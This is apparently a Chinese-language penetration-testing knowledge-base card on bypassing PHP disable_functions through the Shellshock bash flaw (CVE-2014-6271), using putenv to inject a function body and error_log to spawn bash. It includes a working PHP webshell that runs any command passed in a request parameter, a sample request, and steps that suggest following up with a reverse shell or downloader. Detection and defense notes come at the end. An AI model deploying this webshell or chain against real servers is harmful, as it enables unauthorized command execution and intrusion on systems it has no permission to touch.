---
id: web-php-rce-disable-functions-shellshock-putenv-errorlog
title: PHP Shellshock（CVE-2014-6271）绕过 disable_functions：putenv 注入函数体 + error_log 触发 bash
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-shellshock-putenv-errorlog
tags:
- php
- shellshock
- cve-2014-6271
- bash
- putenv
- error-log
- disable-functions
- bypass
cve:
- CVE-2014-6271
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: PHP < 5.6.2 且 bash <= 4.3（原文利用条件）
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:48:21+08:00'
  notes: 已对照原文与图17-19核对：图17 env x=... 检测输出 vulnerable；图18 上传 /var/tmp/exp_cve2014-6271.php；图19 include 后 cmd=whoami 回显 www-data。原 EXP 中 mail() 被注释、实际用 error_log("a",1) 触发，卡片 PoC 与之一致；putenv("PHP_LOL=() { x; }; $cmd >$tmp 2>&1") 一致。affected_versions 原卡片缺字段，已按原文利用条件设置为 "PHP < 5.6.2 且 bash <= 4.3（原文利用条件）"（注：EXP 注释自称 tested on 5.6.2，与原文条件表述存在出入，按任务要求以原文标记为准）。dedup 复核：库内 Shellshock 卡均为 DHCP/SSH 场景，与 PHP disable_functions 触发链不同，非同链。
url: /docs/web/php/rce/web-php-rce-disable-functions-shellshock-putenv-errorlog/
draft: false
kb_aliases:
- PHP 破壳绕过 disable_functions
- Shellshock PHP bypass
- putenv error_log 执行命令
- CVE-2014-6271 PHP
- bash 环境变量函数注入
---

## 一句话结论

目标 PHP < 5.6.2 且系统 bash <= 4.3（存在破壳漏洞 CVE-2014-6271）时，webshell 可用 `putenv("PHP_LOL=() { x; }; <cmd> > /tmp/out 2>&1")` 把恶意函数体写进环境变量，再调用 `error_log('a',1)` 让 PHP 启动子进程（sendmail/bash）继承该环境变量；有漏洞的 bash 解析 `() { ...; };` 后会继续执行后面的命令，从而在 disable_functions 全禁的情况下恢复命令执行。

## 原理

- Shellshock 的根因：bash 在导入环境变量时，若变量值形如 `() { :; };` 会把它当函数定义解析，且旧版本在解析函数定义后没有停止，继续执行分号后的内容。把 `() { x; }; cmd` 放进任意环境变量即可触发。
- PHP 侧的触发链：`putenv()` 设置的环境变量会被 PHP 进程启动的子进程继承；`error_log('a', 1)` 或 `mail()` 会通过 `popen`/`sendmail` 启动一个 shell（bash），该子进程在启动时导入环境变量，触发 Shellshock 执行 `cmd`。
- 该链路不调用 `system/exec/shell_exec/passthru/proc_open/popen` 等被禁函数——`putenv` 与 `error_log` 通常不在黑名单里，bash 的解析漏洞发生在子进程内，PHP 的 disable_functions 无法约束。
- 适用范围来自 PHP 版本与 bash 版本：PHP 5.6.2 起 `mail.c` 对 sendmail 调用做了加固（避免把用户环境变量直接传给 shell），bash 4.3 之后的补丁修复了函数解析；原文条件写作「php < 5.6.2 & bash <= 4.3」。
- 执行身份与 Web 进程一致；输出通过重定向写文件再由 `file_get_contents` 读回，因为 error_log 路径没有 stdout。

## 触发条件

- PHP < 5.6.2，且存在可调用的 `putenv` 与 `error_log`/`mail`（未被 disable_functions 禁用，或黑名单漏网）。
- 系统 bash <= 4.3（可用 `env x='() { :;}; echo vulnerable' bash -c "echo test"` 验证，输出 vulnerable 即存在）。
- Web 进程可写临时目录（用于输出重定向）。
- 已获得 PHP 代码执行（webshell/文件包含）。

## 利用步骤

1. 在目标上执行破壳检测：`env x='() { :;}; echo vulnerable' bash -c "echo this is a test"`，出现 vulnerable 说明可打。
2. 上传 shellshock 版 webshell（EXP 见 PoC）：`putenv("PHP_LOL=() { x; }; $cmd >$tmp 2>&1")`，再 `error_log('a',1)` 触发子进程。
3. 通过参数传入命令（如 `cmd=id`），脚本读回 `$tmp` 内容并 unlink。
4. 用 `whoami/id` 验证执行身份，随后替换为反弹 shell/下载器等。

## PoC

```php
<?php
function shellshock($cmd) {
    $tmp = tempnam(".", "data");
    putenv("PHP_LOL=() { x; }; $cmd >$tmp 2>&1");
    error_log('a', 1);   // 触发 sendmail/bash 子进程
    $output = @file_get_contents($tmp);
    @unlink($tmp);
    if ($output != "") return $output;
    else return "No output, or not vuln.";
}
echo shellshock($_REQUEST["cmd"]);
?>
```

```http
GET /shell.php?cmd=whoami HTTP/1.1
Host: target
# 回显：www-data
```

```bash
# 漏洞存在性检测
env x='() { :;}; echo vulnerable' bash -c "echo this is a test"
```

## 变体与关联

- 变体：触发函数可换成 `mail()`（调用 sendmail 时同样继承环境变量）；PHP 5.6.2 之前 mail.c 直接把环境传给 shell。
- 变体：环境变量名任意（`PHP_LOL`、`HTTP_*` 等），只要能进入子进程环境；也可用 `HTTP_PROXY` 一类 CGI 环境变量。
- 关联：[[pentest-lateral-movement-shellshock-dhcp-option-114-client-rce]]——Shellshock 在 DHCP 客户端场景的利用。
- 关联：[[pentest-privilege-escalation-shellshock-ssh-forcedcommand-original-command]]——Shellshock 在 SSH ForcedCommand 场景的利用。
- 限制：PHP >=5.6.2 或 bash 已打补丁时失效；`putenv`/`error_log` 被禁用/拦截时需换触发函数。

## 检测与防御

- 防御：升级 bash 至修复版本；升级 PHP >=5.6.2（mail.c 加固）；disable_functions 同时禁用 `putenv`、`mail`、`error_log` 等可触发子进程的函数，并配合 open_basedir。
- 防御：Web 进程降权，禁用不必要的外部命令；容器/沙箱中运行 PHP。
- 检测：进程环境变量中出现 `() {`、`};` 等函数体特征；Web 进程启动 bash/sendmail 且参数/环境异常；临时目录出现命令输出文件；bash 版本扫描。
